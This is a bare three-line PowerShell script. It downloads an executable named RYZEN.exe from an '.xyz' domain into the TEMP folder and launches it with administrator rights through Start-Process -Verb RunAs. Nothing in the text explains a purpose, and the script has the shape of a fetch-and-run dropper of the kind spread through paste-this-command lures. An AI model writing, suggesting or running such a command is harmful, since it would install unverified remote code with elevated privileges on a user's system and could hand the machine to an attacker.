$exe="$env:TEMP\RYZEN.exe"
iwr "https://ryzenxstore.sync-x.xyz/RYZEN.exe" -OutFile $exe -UseBasicParsing
Start-Process $exe -Verb RunAs